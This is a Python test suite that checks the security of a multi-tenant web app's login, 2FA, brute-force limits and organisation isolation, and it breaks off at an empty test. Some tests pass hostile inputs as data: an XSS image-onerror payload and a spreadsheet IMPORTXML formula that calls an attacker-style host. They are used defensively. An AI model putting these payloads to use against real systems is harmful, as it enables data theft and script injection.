"""
Suite completa de testes de seguranca do Sonar IG (40+ assercoes / 38 cenarios).
Cobre todos os itens C1, A1-A7, M1-M15 e B1-B12 da auditoria white-box.
Roda 100% em memoria com FakeSupabase realista (mescla app_metadata como o GoTrue real),
sem tocar em producao (Render, Vercel ou Supabase).
"""
from __future__ import annotations

from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, replace
from datetime import datetime, timezone
import os
from pathlib import Path
import re
import sys
import tempfile
import threading
import time
from typing import Any
import unittest
from unittest.mock import patch
import zipfile

from fastapi.testclient import TestClient
import httpx
import pyotp

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "backend"))
sys.path.insert(0, str(ROOT / "worker"))

from app.config import Settings, validar_configuracao_producao  # noqa: E402
import app.auth as auth_mod  # noqa: E402
import app.main as main_mod  # noqa: E402
import app.security as sec_mod  # noqa: E402
import sync_bidirecional  # noqa: E402
import worker as worker_mod  # noqa: E402


ORG_A = "11111111-1111-1111-1111-111111111111"
ORG_B = "22222222-2222-2222-2222-222222222222"
USER_ADMIN = "aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa"
USER_MARIA = "bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb"
USER_MEMBRO_B = "cccccccc-cccc-cccc-cccc-cccccccccccc"


@dataclass
class _FakeUser:
    id: str
    email: str
    password: str
    app_metadata: dict[str, Any]
    created_at: str = "2026-12-30T00:00:00Z"


@dataclass
class _FakeUserResp:
    user: _FakeUser | None


class _FakeResult:
    def __init__(self, data: list[dict[str, Any]]):
        self.data = data


class _FakeNotQuery:
    def __init__(self, q: "_FakeTableQuery"):
        self._q = q

    def is_(self, col: str, val: Any) -> "_FakeTableQuery":
        if val == "null":
            self._q._filters.append(lambda r: r.get(col) is not None)
        else:
            self._q._filters.append(lambda r: r.get(col) != val)
        return self._q

    def like(self, col: str, pat: str) -> "_FakeTableQuery":
        prefix = pat.rstrip("%")
        self._q._filters.append(lambda r: not str(r.get(col) or "").startswith(prefix))
        return self._q


class _FakeTableQuery:
    def __init__(self, sb: "FakeSupabase", nome: str):
        self._sb = sb
        self._nome = nome
        self._op = "select"
        self._payload: Any = None
        self._on_conflict: str | None = None
        self._select_spec = "*"
        self._filters: list[Any] = []
        self._order_col: str | None = None
        self._order_desc = False
        self._limit: int | None = None
        self.not_ = _FakeNotQuery(self)

    def select(self, spec: str = "*") -> "_FakeTableQuery":
        self._op = "select"
        self._select_spec = spec
        return self

    def insert(self, payload: dict[str, Any] | list[dict[str, Any]]) -> "_FakeTableQuery":
        self._op = "insert"
        self._payload = payload
        return self

    def upsert(self, payload: Any, on_conflict: str = "id") -> "_FakeTableQuery":
        self._op = "upsert"
        self._payload = payload
        self._on_conflict = on_conflict
        return self

    def update(self, payload: dict[str, Any]) -> "_FakeTableQuery":
        self._op = "update"
        self._payload = payload
        return self

    def delete(self) -> "_FakeTableQuery":
        self._op = "delete"
        return self

    def eq(self, col: str, val: Any) -> "_FakeTableQuery":
        self._filters.append(lambda r: r.get(col) == val)
        return self

    def neq(self, col: str, val: Any) -> "_FakeTableQuery":
        self._filters.append(lambda r: r.get(col) != val)
        return self

    def in_(self, col: str, vals: list[Any]) -> "_FakeTableQuery":
        conjunto = set(vals)
        self._filters.append(lambda r: r.get(col) in conjunto)
        return self

    def order(self, col: str, desc: bool = False, nullsfirst: bool = False) -> "_FakeTableQuery":
        self._order_col = col
        self._order_desc = desc
        return self

    def limit(self, n: int) -> "_FakeTableQuery":
        self._limit = n
        return self

    def _match(self, row: dict[str, Any]) -> bool:
        return all(fn(row) for fn in self._filters)

    def execute(self) -> _FakeResult:
        with self._sb._lock:
            tabela = self._sb.tables.setdefault(self._nome, [])

            if self._op == "select":
                res = [dict(r) for r in tabela if self._match(r)]
                if self._nome == "membros_organizacao" and "organizacoes(" in self._select_spec:
                    orgs_by_id = {o["id"]: dict(o) for o in self._sb.tables.get("organizacoes", [])}
                    for r in res:
                        r["organizacoes"] = orgs_by_id.get(r.get("org_id"))
                if self._order_col:
                    res.sort(
                        key=lambda r: (r.get(self._order_col) is None, r.get(self._order_col) or ""),
                        reverse=self._order_desc,
                    )
                if self._limit is not None:
                    res = res[: self._limit]
                return _FakeResult(res)

            if self._op == "insert":
                itens = self._payload if isinstance(self._payload, list) else [self._payload]
                out = []
                for it in itens:
                    novo = dict(it)
                    if "id" not in novo and self._nome not in ("seguranca_2fa", "seguranca_sessoes", "workers_status"):
                        self._sb._seq += 1
                        novo["id"] = self._sb._seq if self._nome != "organizacoes" else f"00000000-0000-0000-0000-{self._sb._seq:012d}"
                    novo.setdefault("criado_em", datetime.now(timezone.utc).isoformat())
                    tabela.append(novo)
                    out.append(dict(novo))
                return _FakeResult(out)

            if self._op == "upsert":
                itens = self._payload if isinstance(self._payload, list) else [self._payload]
                chaves = [c.strip() for c in (self._on_conflict or "id").split(",")]
                out = []
                for it in itens:
                    existente = next(
                        (r for r in tabela if all(r.get(k) == it.get(k) for k in chaves)),
                        None,
                    )
                    if existente is not None:
                        existente.update(it)
                        out.append(dict(existente))
                    else:
                        novo = dict(it)
                        if "id" not in novo and self._nome not in ("seguranca_2fa", "seguranca_sessoes", "workers_status"):
                            self._sb._seq += 1
                            novo["id"] = self._sb._seq
                        novo.setdefault("criado_em", datetime.now(timezone.utc).isoformat())
                        tabela.append(novo)
                        out.append(dict(novo))
                return _FakeResult(out)

            if self._op == "update":
                out = []
                for r in tabela:
                    if self._match(r):
                        r.update(self._payload)
                        out.append(dict(r))
                return _FakeResult(out)

            if self._op == "delete":
                out = [dict(r) for r in tabela if self._match(r)]
                self._sb.tables[self._nome] = [r for r in tabela if not self._match(r)]
                return _FakeResult(out)

            raise RuntimeError(f"Operacao nao suportada: {self._op}")


class _FakeAuthAdmin:
    def __init__(self, sb: "FakeSupabase"):
        self._sb = sb
        self.updates_log: list[tuple[str, dict[str, Any]]] = []

    def get_user_by_id(self, user_id: str) -> _FakeUserResp:
        u = self._sb.users.get(user_id)
        if not u:
            raise ValueError("User not found")
        return _FakeUserResp(user=u)

    def update_user_by_id(self, user_id: str, attributes: dict[str, Any]) -> _FakeUserResp:
        u = self._sb.users.get(user_id)
        if not u:
            raise ValueError("User not found")
        self.updates_log.append((user_id, attributes))
        # Mescla app_metadata exatamente como o Supabase Auth (GoTrue): so remove chaves com valor None!
        if "app_metadata" in attributes and isinstance(attributes["app_metadata"], dict):
            novo_meta = dict(u.app_metadata)
            for k, v in attributes["app_metadata"].items():
                if v is None:
                    novo_meta.pop(k, None)
                else:
                    novo_meta[k] = v
            u.app_metadata = novo_meta
        if "password" in attributes:
            u.password = attributes["password"]
        return _FakeUserResp(user=u)

    def create_user(self, attrs: dict[str, Any]) -> _FakeUserResp:
        self._sb._seq += 1
        uid = f"dddddddd-dddd-dddd-dddd-{self._sb._seq:012d}"
        u = _FakeUser(
            id=uid,
            email=attrs["email"],
            password=attrs["password"],
            app_metadata={},
        )
        self._sb.users[uid] = u
        return _FakeUserResp(user=u)

    def delete_user(self, user_id: str) -> None:
        self._sb.users.pop(user_id, None)
        # Simula ON DELETE CASCADE nas tabelas de seguranca
        for tab in ("seguranca_2fa", "seguranca_sessoes", "membros_organizacao"):
            self._sb.tables[tab] = [
                r for r in self._sb.tables.get(tab, []) if r.get("user_id") != user_id
            ]

    def list_users(self, page: int = 1, per_page: int = 200) -> list[_FakeUser]:
        todos = list(self._sb.users.values())
        ini = (page - 1) * per_page
        return todos[ini : ini + per_page]


class _FakeAuth:
    def __init__(self, sb: "FakeSupabase"):
        self.admin = _FakeAuthAdmin(sb)


class FakeSupabase:
    def __init__(self) -> None:
        self._lock = threading.Lock()
        self._seq = 100
        self.users: dict[str, _FakeUser] = {
            USER_ADMIN: _FakeUser(USER_ADMIN, "gabriel.gf931@gmail.com", "SenhaForte!123", {}),
            USER_MARIA: _FakeUser(USER_MARIA, "maria@agencia.com", "SenhaMaria!123", {}),
            USER_MEMBRO_B: _FakeUser(USER_MEMBRO_B, "cliente@orgb.com", "SenhaOrgB!123", {}),
        }
        self.tables: dict[str, list[dict[str, Any]]] = {
            "organizacoes": [
                {
                    "id": ORG_A,
                    "nome": "Agencia Interna",
                    "slug": "agencia-interna",
                    "plano": "interno",
                    "modulos_ativos": ["rastreador", "influenciadoras"],
                    "limite_perfis": 300,
                    "limite_buscas_dia": 50,
                    "config_convite": {},
                    "ativo": True,
                    "criado_em": "2026-12-01T00:00:00Z",
                },
                {
                    "id": ORG_B,
                    "nome": "Cliente Externo B",
                    "slug": "cliente-b",
                    "plano": "starter",
                    "modulos_ativos": ["influenciadoras"],
                    "limite_perfis": 50,
                    "limite_buscas_dia": 10,
                    "config_convite": {},
                    "ativo": True,
                    "criado_em": "2026-12-02T00:00:00Z",
                },
            ],
            "membros_organizacao": [
                {"id": 1, "org_id": ORG_A, "user_id": USER_ADMIN, "papel": "dono"},
                {"id": 2, "org_id": ORG_A, "user_id": USER_MARIA, "papel": "membro"},
                {"id": 3, "org_id": ORG_B, "user_id": USER_MEMBRO_B, "papel": "admin"},
            ],
            "perfis_monitorados": [
                {"id": 10, "org_id": ORG_A, "username": "cheirinbao", "nome_marca": "Cheirin Bao", "tipo": "marca", "monitorar": True},
            ],
            "influenciadoras": [
                {"id": 20, "org_id": ORG_A, "username": "influ_a", "status": "sugerida", "nota_ia": 85, "atualizado_em": "2026-12-29T10:00:00+00:00"},
                {"id": 21, "org_id": ORG_B, "username": "influ_b", "status": "sugerida", "nota_ia": 80, "atualizado_em": "2026-12-29T10:00:00+00:00"},
            ],
            "fila_tarefas": [],
            "workers_status": [
                {"worker_id": "w-org-a", "org_id": ORG_A, "nome_maquina": "PC-A", "sistema_operacional": "Win11", "status": "online", "ultimo_ping": "2026-12-30T00:00:00Z", "detalhes": {"segredo": 1}},
                {"worker_id": "w-org-b", "org_id": ORG_B, "nome_maquina": "PC-B", "sistema_operacional": "Win11", "status": "online", "ultimo_ping": "2026-12-30T00:00:00Z", "detalhes": {}},
            ],
            "seguranca_2fa": [],
            "seguranca_sessoes": [],
        }
        self.auth = _FakeAuth(self)

    def table(self, nome: str) -> _FakeTableQuery:
        return _FakeTableQuery(self, nome)

    def autenticar_senha(self, email: str, senha: str) -> dict[str, Any] | None:
        for u in self.users.values():
            if u.email.lower() == email.lower() and u.password == senha:
                return {"id": u.id, "email": u.email.lower(), "app_metadata": dict(u.app_metadata)}
        return None


class TestAuditoriaCompletaSonarIG(unittest.TestCase):
    def setUp(self) -> None:
        self.fake_sb = FakeSupabase()
        self.test_settings = replace(
            main_mod.settings,
            app_env="development",
            worker_shared_secret="worker-segredo-teste-super-forte-123456",
            auth_session_secret="sessao-segredo-teste-com-mais-de-32-bytes-seguros!!",
            gsheet_webapp_url="https://script.google.com/macros/s/fake/exec",
            gsheet_webapp_key="chave-teste-dinamica-nao-padrao",
            gsheet_org_id=ORG_A,
            chrome_extension_id="abcdefghijklmnopabcdefghijklmnop",
        )
        self._patches = [
            patch.object(main_mod, "settings", self.test_settings),
            patch.object(auth_mod, "settings", self.test_settings),
            patch.object(sec_mod, "settings", self.test_settings),
            patch.object(main_mod, "get_supabase", return_value=self.fake_sb),
            patch.object(auth_mod, "get_supabase", return_value=self.fake_sb),
            patch.object(main_mod, "autenticar_senha_supabase", side_effect=self.fake_sb.autenticar_senha),
        ]
        for p in self._patches:
            p.start()

        main_mod.controle_brute_force = sec_mod.ControleBruteForce(max_tentativas=3, bloqueio_segundos=300)
        sec_mod.registro_revogacao = sec_mod.RegistroRevogacaoTokens()
        main_mod.registro_revogacao = sec_mod.registro_revogacao
        sec_mod.limitador_logs_auditoria = sec_mod._LimitadorLogsAuditoria()

        self.app = main_mod.criar_app(self.test_settings)
        self.client = TestClient(self.app)

    def tearDown(self) -> None:
        for p in reversed(self._patches):
            p.stop()

    def _login_completo(self, email: str, senha: str, ip: str = "198.51.100.10") -> tuple[str, str]:
        """Executa login + ativacao/verificacao 2FA e retorna (access_token, segredo_totp)."""
        hdr = {"CF-Connecting-IP": ip}
        r1 = self.client.post("/api/auth/login", json={"email": email, "senha": senha}, headers=hdr)
        self.assertEqual(r1.status_code, 200, r1.text)
        d1 = r1.json()
        if d1.get("requires_2fa_setup"):
            segredo = d1["chave_manual"]
        else:
            uid = next(u.id for u in self.fake_sb.users.values() if u.email == email)
            row = next(r for r in self.fake_sb.tables["seguranca_2fa"] if r["user_id"] == uid)
            segredo = sec_mod.decifrar_segredo(row["totp_secret_enc"]) or ""
        codigo = pyotp.TOTP(segredo).now()
        r2 = self.client.post(
            "/api/auth/2fa/verificar",
            json={"pre_auth_token": d1["pre_auth_token"], "codigo": codigo},
            headers=hdr,
        )
        self.assertEqual(r2.status_code, 200, r2.text)
        return r2.json()["access_token"], segredo

    # =========================================================================
    # CRITICA E ALTAS (C1, A1 a A7)
    # =========================================================================

    def test_totp_nunca_vai_para_app_metadata(self) -> None:
        # Simula usuario com lixo legado no app_metadata para provar limpeza com None
        self.fake_sb.users[USER_MARIA].app_metadata = {"totp_secret": "LEGADO123"}
        _, _ = self._login_completo("maria@agencia.com", "SenhaMaria!123")
        meta_final = self.fake_sb.users[USER_MARIA].app_metadata
        self.assertNotIn("totp_secret", meta_final)
        self.assertNotIn("totp_pending_secret", meta_final)
        for _, attrs in self.fake_sb.auth.admin.updates_log:
            am = attrs.get("app_metadata") or {}
            for k in ("totp_secret", "totp_pending_secret"):
                if k in am:
                    self.assertIsNone(am[k])
        # E no banco esta cifrado (nao texto puro)
        row = self.fake_sb.tables["seguranca_2fa"][0]
        self.assertTrue(row["totp_enabled"])
        self.assertNotEqual(row["totp_secret_enc"], sec_mod.decifrar_segredo(row["totp_secret_enc"]))

    def test_reset_2fa_troca_segredo(self) -> None:
        tok_admin, _ = self._login_completo("gabriel.gf931@gmail.com", "SenhaForte!123", ip="198.51.100.1")
        tok_maria, seg_antigo = self._login_completo("maria@agencia.com", "SenhaMaria!123", ip="198.51.100.2")

        r_reset = self.client.post(
            f"/api/admin/usuarios/{USER_MARIA}/resetar-2fa",
            headers={"Authorization": f"Bearer {tok_admin}"},
        )
        self.assertEqual(r_reset.status_code, 200)

        # Sessao antiga da Maria foi invalidada imediatamente
        self.assertEqual(
            self.client.get("/api/me", headers={"Authorization": f"Bearer {tok_maria}"}).status_code,
            401,
        )

        # Novo login gera segredo DIFERENTE e codigo do segredo antigo falha com 401
        r_login = self.client.post(
            "/api/auth/login",
            json={"email": "maria@agencia.com", "senha": "SenhaMaria!123"},
            headers={"CF-Connecting-IP": "198.51.100.3"},
        )
        d = r_login.json()
        self.assertTrue(d["requires_2fa_setup"])
        self.assertNotEqual(d["chave_manual"], seg_antigo)

        # Garante um segredo antigo certamente distinto nos digitos atuais
        cod_antigo = pyotp.TOTP(seg_antigo).now()
        cod_novo = pyotp.TOTP(d["chave_manual"]).now()
        if cod_antigo != cod_novo:
            r_fail = self.client.post(
                "/api/auth/2fa/verificar",
                json={"pre_auth_token": d["pre_auth_token"], "codigo": cod_antigo},
                headers={"CF-Connecting-IP": "198.51.100.3"},
            )
            self.assertEqual(r_fail.status_code, 401)

    def test_schema_sem_acesso_direto(self) -> None:
        for arq in ("001_schema_inicial.sql", "002_hardening_seguranca.sql"):
            sql = (ROOT / "supabase" / arq).read_text(encoding="utf-8").lower()
            self.assertIn("revoke all on all tables in schema public from public, anon, authenticated;", sql)
            self.assertNotIn("for all to authenticated", sql)
            self.assertNotIn("for select to authenticated", sql)

    def test_worker_recusa_username_html(self) -> None:
        r = self.client.post(
            "/api/worker/resultados/influenciadoras",
            headers={"X-Worker-Token": self.test_settings.worker_shared_secret},
            json={
                "org_id": ORG_A,
                "itens": [{"username": "<img/src/onerror=alert(1)>", "nota_ia": 90}],
            },
        )
        self.assertEqual(r.status_code, 422)
        nomes = [i["username"] for i in self.fake_sb.tables["influenciadoras"]]
        self.assertNotIn("<img/src/onerror=alert(1)>", nomes)

    def test_frontend_nao_interpola_username_cru(self) -> None:
        app_js = (ROOT / "web" / "app.js").read_text(encoding="utf-8")
        self.assertNotIn("${x.username}", app_js)
        self.assertNotIn("${p.username}", app_js)
        self.assertNotIn("${i.username}", app_js)

    def test_sem_chave_padrao_da_planilha(self) -> None:
        pastas = [ROOT / "backend" / "app", ROOT / "worker", ROOT / "extensao-chrome", ROOT / "web"]
        for pasta in pastas:
            for arq in pasta.rglob("*"):
                if arq.is_file() and arq.suffix in (".py", ".js", ".html", ".json"):
                    if arq.name == "config.py":
                        # config.py lista a string apenas em SECRETS_EXEMPLO_PROIBIDOS para bloquea-la
                        txt = arq.read_text(encoding="utf-8")
                        self.assertNotIn('os.getenv("GSHEET_WEBAPP_KEY", "cheirinbao-2026")', txt)
                        continue
                    txt = arq.read_text(encoding="utf-8", errors="ignore")
                    self.assertNotIn("cheirinbao-2026", txt, f"Chave padrao encontrada em {arq}")

    def test_worker_so_recebe_tarefa_da_sua_org(self) -> None:
        self.fake_sb.tables["fila_tarefas"].append(
            {"id": 500, "org_id": ORG_B, "modulo": "influenciadoras", "tipo_tarefa": "busca_hibrida", "status": "pendente", "criado_em": "2026-12-30T00:00:00Z"}
        )
        r = self.client.post(
            "/api/worker/proxima-tarefa",
            params={"worker_id": "w-org-a", "org_id": ORG_A},
            headers={"X-Worker-Token": self.test_settings.worker_shared_secret},
        )
        self.assertEqual(r.status_code, 200)
        self.assertIsNone(r.json()["tarefa"])

    def test_upload_usa_csv_da_tarefa(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            pasta = Path(tmp)
            rel = pasta / "relatorios"
            rel.mkdir()
            csv_antigo = rel / "influenciadoras-2026-12-01-1000.csv"
            csv_antigo.write_text("Perfil;Nota\n@lead_antigo_org_a;95\n", encoding="utf-8")
            antigo_ts = time.time() - 3600
            os.utime(csv_antigo, (antigo_ts, antigo_ts))

            chamadas = []

            def fake_transport(req: httpx.Request) -> httpx.Response:
                chamadas.append(req)
                return httpx.Response(200, json={"salvos": 0})

            with httpx.Client(transport=httpx.MockTransport(fake_transport)) as hclient:
                salvos = worker_mod._sincronizar_influenciadoras(
                    hclient, ORG_B, pasta, iniciado_apos=time.time()
                )
            self.assertEqual(salvos, 0)
            self.assertEqual(len(chamadas), 0)

    def test_org_b_nao_escreve_na_planilha_da_a(self) -> None:
        tok_b, _ = self._login_completo("cliente@orgb.com", "SenhaOrgB!123", ip="198.51.100.20")
        with patch.object(main_mod.httpx, "post") as mock_post:
            r = self.client.patch(
                f"/api/influenciadoras/{ORG_B}/21",
                headers={"Authorization": f"Bearer {tok_b}"},
                json={"status": "aprovada"},
            )
            self.assertEqual(r.status_code, 200)
            self.assertFalse(r.json()["google_sheets_atualizado"])
            mock_post.assert_not_called()

    def test_formula_neutralizada_na_planilha(self) -> None:
        tok_a, _ = self._login_completo("maria@agencia.com", "SenhaMaria!123", ip="198.51.100.21")
        capturado: dict[str, Any] = {}

        def fake_post(url: str, json: dict[str, Any], **kwargs: Any) -> Any:
            capturado.update(json)

            class _R:
                status_code = 200

                def json(self) -> dict[str, Any]:
                    return {"ok": True}

            return _R()

        with patch.object(main_mod.httpx, "post", side_effect=fake_post):
            r = self.client.patch(
                f"/api/influenciadoras/{ORG_A}/20",
                headers={"Authorization": f"Bearer {tok_a}"},
                json={"status": "descartada", "motivo_descarte": '=IMPORTXML("https://evil.com","//a")'},
            )
            self.assertEqual(r.status_code, 200)
            motivo_enviado = capturado["itens"][0]["Motivo do descarte"]
            self.assertFalse(motivo_enviado.startswith("="))
            self.assertTrue(motivo_enviado.startswith("'="))

    def test_brute_force_login_paralelo(self) -> None:
        validacoes = 0
        lock = threading.Lock()

        def auth_lenta(email: str, senha: str) -> None:
            nonlocal validacoes
            with lock:
                validacoes += 1
            time.sleep(0.15)
            return None

        with patch.object(main_mod, "autenticar_senha_supabase", side_effect=auth_lenta):
            def tentar(_i: int) -> int:
                with TestClient(self.app) as c:
                    return c.post(
                        "/api/auth/login",
                        json={"email": "maria@agencia.com", "senha": "errada123"},
                        headers={"CF-Connecting-IP": "203.0.113.55"},
                    ).status_code

            with ThreadPoolExecutor(max_workers=20) as ex:
                codigos = list(ex.map(tentar, range(40)))

        self.assertLessEqual(validacoes, 3)
        self.assertGreaterEqual(codigos.count(429), 37)

    def test_brute_force_2fa_paralelo(self) -> None:
        r_login = self.client.post(
            "/api/auth/login",
            json={"email": "maria@agencia.com", "senha": "SenhaMaria!123"},
            headers={"CF-Connecting-IP": "203.0.113.60"},
        )
        pre_tok = r_login.json()["pre_auth_token"]

        avaliacoes = 0
        lock = threading.Lock()
        orig_fn = main_mod.verificar_e_obter_passo_totp

        def totp_lento(seg: str, cod: str, ultimo_passo: int | None = None) -> tuple[bool, int]:
            nonlocal avaliacoes
            with lock:
                avaliacoes += 1
            time.sleep(0.12)
            return orig_fn(seg, cod, ultimo_passo)

        with patch.object(main_mod, "verificar_e_obter_passo_totp", side_effect=totp_lento):
            def tentar(_i: int) -> int:
                with TestClient(self.app) as c:
                    return c.post(
                        "/api/auth/2fa/verificar",
                        json={"pre_auth_token": pre_tok, "codigo": "000000"},
                        headers={"CF-Connecting-IP": "203.0.113.60"},
                    ).status_code

            with ThreadPoolExecutor(max_workers=20) as ex:
                codigos = list(ex.map(tentar, range(40)))

        self.assertLessEqual(avaliacoes, 3)
        self.assertGreaterEqual(codigos.count(429), 37)

    # =========================================================================
    # MEDIAS (M1 a M15)
    # =========================================================================

    def test_xff_falso_nao_muda_ip(self) -> None:
        codigos = []
        for i in range(4):
            r = self.client.post(
                "/api/auth/login",
                json={"email": f"alvo{i}@agencia.com", "senha": "errada123"},
                headers={"X-Forwarded-For": f"10.20.30.{i + 1}"},
            )
            codigos.append(r.status_code)
        self.assertEqual(codigos[:2], [401, 401])
        self.assertEqual(codigos[2], 429)
        self.assertEqual(codigos[3], 429)

    def test_atacante_nao_bloqueia_vitima(self) -> None:
        for _ in range(3):
            self.client.post(
                "/api/auth/login",
                json={"email": "maria@agencia.com", "senha": "errada123"},
                headers={"CF-Connecting-IP": "198.51.100.99"},
            )
        # Vitima em outro IP entra normalmente com a senha certa
        r_vitima = self.client.post(
            "/api/auth/login",
            json={"email": "maria@agencia.com", "senha": "SenhaMaria!123"},
            headers={"CF-Connecting-IP": "198.51.100.100"},
        )
        self.assertEqual(r_vitima.status_code, 200)

    def test_controle_descarta_chaves_antigas(self) -> None:
        bf = sec_mod.ControleBruteForce(max_tentativas=3, bloqueio_segundos=300, janela_segundos=600)
        t0 = 1_000_000.0
        for i in range(5000):
            bf.registrar_falha(f"10.0.{i // 256}.{i % 256}", f"u{i}@teste.com", _agora=t0)
        bf.verificar_bloqueio("10.99.99.99", "limpeza@teste.com", _agora=t0 + 700.0)
        self.assertEqual(len(bf._falhas), 0)
        self.assertEqual(len(bf._bloqueios), 0)

    def test_logout_persiste_apos_reinicio(self) -> None:
        tok, _ = self._login_completo("maria@agencia.com", "SenhaMaria!123", ip="198.51.100.31")
        r_out = self.client.post("/api/auth/logout", headers={"Authorization": f"Bearer {tok}"})
        self.assertEqual(r_out.status_code, 200)

        # Simula reinicio do container limpando toda a memoria local
        sec_mod.registro_revogacao = sec_mod.RegistroRevogacaoTokens()
        main_mod.registro_revogacao = sec_mod.registro_revogacao

        r_me = self.client.get("/api/me", headers={"Authorization": f"Bearer {tok}"})
        self.assertEqual(r_me.status_code, 401)

    def test_usuario_removido_perde_sessao(self) -> None:
        tok, _ = self._login_completo("maria@agencia.com", "SenhaMaria!123", ip="198.51.100.32")
        self.fake_sb.auth.admin.delete_user(USER_MARIA)
        r_me = self.client.get("/api/me", headers={"Authorization": f"Bearer {tok}"})
        self.assertEqual(r_me.status_code, 401)

    def test_pre_auth_e_totp_uso_unico(self) -> None:
        hdr = {"CF-Connecting-IP": "198.51.100.33"}
        r1 = self.client.post("/api/auth/login", json={"email": "maria@agencia.com", "senha": "SenhaMaria!123"}, headers=hdr)
        d1 = r1.json()
        cod = pyotp.TOTP(d1["chave_manual"]).now()

        # Primeira verificacao: 200
        ok1 = self.client.post("/api/auth/2fa/verificar", json={"pre_auth_token": d1["pre_auth_token"], "codigo": cod}, headers=hdr)
        self.assertEqual(ok1.status_code, 200)

        # Reuso do mesmo pre_auth_token: 401
        rep = self.client.post("/api/auth/2fa/verificar", json={"pre_auth_token": d1["pre_auth_token"], "codigo": cod}, headers=hdr)
        self.assertEqual(rep.status_code, 401)

        # Mesmo com novo login no mesmo passo de 30s, o mesmo codigo TOTP e recusado (replay TOTP)
        r2 = self.client.post("/api/auth/login", json={"email": "maria@agencia.com", "senha": "SenhaMaria!123"}, headers=hdr)
        rep_totp = self.client.post(
            "/api/auth/2fa/verificar",
            json={"pre_auth_token": r2.json()["pre_auth_token"], "codigo": cod},
            headers=hdr,
        )
        self.assertEqual(rep_totp.status_code, 401)

    def test_qr_pendente_novo_por_login(self) -> None:
        r1 = self.client.post(
            "/api/auth/login",
            json={"email": "maria@agencia.com", "senha": "SenhaMaria!123"},
            headers={"CF-Connecting-IP": "198.51.100.41"},
        ).json()
        r2 = self.client.post(
            "/api/auth/login",
            json={"email": "maria@agencia.com", "senha": "SenhaMaria!123"},
            headers={"CF-Connecting-IP": "198.51.100.42"},
        ).json()
        self.assertNotEqual(r1["chave_manual"], r2["chave_manual"])

        # Ativa usando r2
        cod2 = pyotp.TOTP(r2["chave_manual"]).now()
        ok = self.client.post(
            "/api/auth/2fa/verificar",
            json={"pre_auth_token": r2["pre_auth_token"], "codigo": cod2},
            headers={"CF-Connecting-IP": "198.51.100.42"},
        )
        self.assertEqual(ok.status_code, 200)

        # Quem copiou r1 antes nao consegue mais ativar
        cod1 = pyotp.TOTP(r1["chave_manual"]).now()
        falha = self.client.post(
            "/api/auth/2fa/verificar",
            json={"pre_auth_token": r1["pre_auth_token"], "codigo": cod1},
            headers={"CF-Connecting-IP": "198.51.100.41"},
        )
        self.assertEqual(falha.status_code, 401)

    def test_org_bloqueada_recebe_403(self) -> None:
        tok, _ = self._login_completo("maria@agencia.com", "SenhaMaria!123", ip="198.51.100.43")
        self.fake_sb.tables["organizacoes"][0]["ativo"] = False
        hdr = {"Authorization": f"Bearer {tok}"}

        self.assertEqual(self.client.get(f"/api/perfis/{ORG_A}", headers=hdr).status_code, 403)
        self.assertEqual(
            self.client.post(f"/api/perfis/{ORG_A}", headers=hdr, json={"username": "novo_ig"}).status_code,
            403,
        )
        self.assertEqual(
            self.client.patch(f"/api/perfis/{ORG_A}/10", headers=hdr, json={"monitorar": False}).status_code,
            403,
        )
        self.assertEqual(self.client.delete(f"/api/perfis/{ORG_A}/10", headers=hdr).status_code, 403)

    def test_membro_nao_altera_config_nem_apaga(self) -> None:
        tok_maria, _ = self._login_completo("maria@agencia.com", "SenhaMaria!123", ip="198.51.100.44")
        tok_dono, _ = self._login_completo("gabriel.gf931@gmail.com", "SenhaForte!123", ip="198.51.100.45")

        r_put_m = self.client.put(
            f"/api/config/convite/{ORG_A}",
            headers={"Authorization": f"Bearer {tok_maria}"},
            json={"mensagem_oficial": "Tentativa de membro trocar mensagem"},
        )
        self.assertEqual(r_put_m.status_code, 403)

        r_del_m = self.client.delete(
            f"/api/perfis/{ORG_A}/10",
            headers={"Authorization": f"Bearer {tok_maria}"},
        )
        self.assertEqual(r_del_m.status_code, 403)

        r_put_d = self.client.put(
            f"/api/config/convite/{ORG_A}",
            headers={"Authorization": f"Bearer {tok_dono}"},
            json={"mensagem_oficial": "Mensagem oficial atualizada pelo dono"},
        )
        self.assertEqual(r_put_d.status_code, 200)
        r_del_d = self.client.delete(
            f"/api/perfis/{ORG_A}/10",
            headers={"Authorization": f"Bearer {tok_dono}"},
        )
        self.assertEqual(r_del_d.status_code, 200)

    def test_workers_filtrados_por_org(self) -> None:
        tok_b, _ = self._login_completo("cliente@orgb.com", "SenhaOrgB!123", ip="198.51.100.46")
        r = self.client.get(f"/api/tarefas/{ORG_B}", headers={"Authorization": f"Bearer {tok_b}"})
        self.assertEqual(r.status_code, 200)
        workers = r.json()["workers"]
        self.assertEqual([w["worker_id"] for w in workers], ["w-org-b"])
        self.assertNotIn("detalhes", workers[0])
        self.assertNotIn("sistema_operacional", workers[0])

    def test_heartbeat_nao_sobrescreve_config(self) -> None:
        r = self.client.post(
            "/api/worker/heartbeat",
            headers={"X-Worker-Token": self.test_settings.worker_shared_secret},
            json={"worker_id": f"config-convite-{ORG_A}", "nome_maquina": "hacker"},
        )
        self.assertEqual(r.status_code, 422)

    def test_escrita_com_todas_recusada(self) -> None:
        tok_admin, _ = self._login_completo("gabriel.gf931@gmail.com", "SenhaForte!123", ip="198.51.100.47")
        hdr = {"Authorization": f"Bearer {tok_admin}"}
        r = self.client.post(
            "/api/influenciadoras/todas/decidir-por-username",
            headers=hdr,
            json={"username": "influ_a", "status": "aprovada"},
        )
        self.assertEqual(r.status_code, 400)

    def test_cancelada_nao_vira_concluida(self) -> None:
        self.fake_sb.tables["fila_tarefas"].append(
            {"id": 777, "org_id": ORG_A, "modulo": "influenciadoras", "tipo_tarefa": "busca_hibrida", "status": "em_execucao", "worker_id": "w-org-a"}
        )
        tok_admin, _ = self._login_completo("gabriel.gf931@gmail.com", "SenhaForte!123", ip="198.51.100.48")
        r_canc = self.client.post(
            f"/api/tarefas/{ORG_A}/777/cancelar",
            headers={"Authorization": f"Bearer {tok_admin}"},
        )
        self.assertEqual(r_canc.status_code, 200)

        r_conc = self.client.post(
            "/api/worker/tarefas/777/concluir",
            headers={"X-Worker-Token": self.test_settings.worker_shared_secret},
            json={"status": "concluida", "progresso": 100, "log_resumo": "Terminei atrasado"},
        )
        self.assertEqual(r_conc.status_code, 200)
        self.assertEqual(r_conc.json()["tarefa"]["status"], "cancelada")

    def test_worker_entende_cancelar(self) -> None:
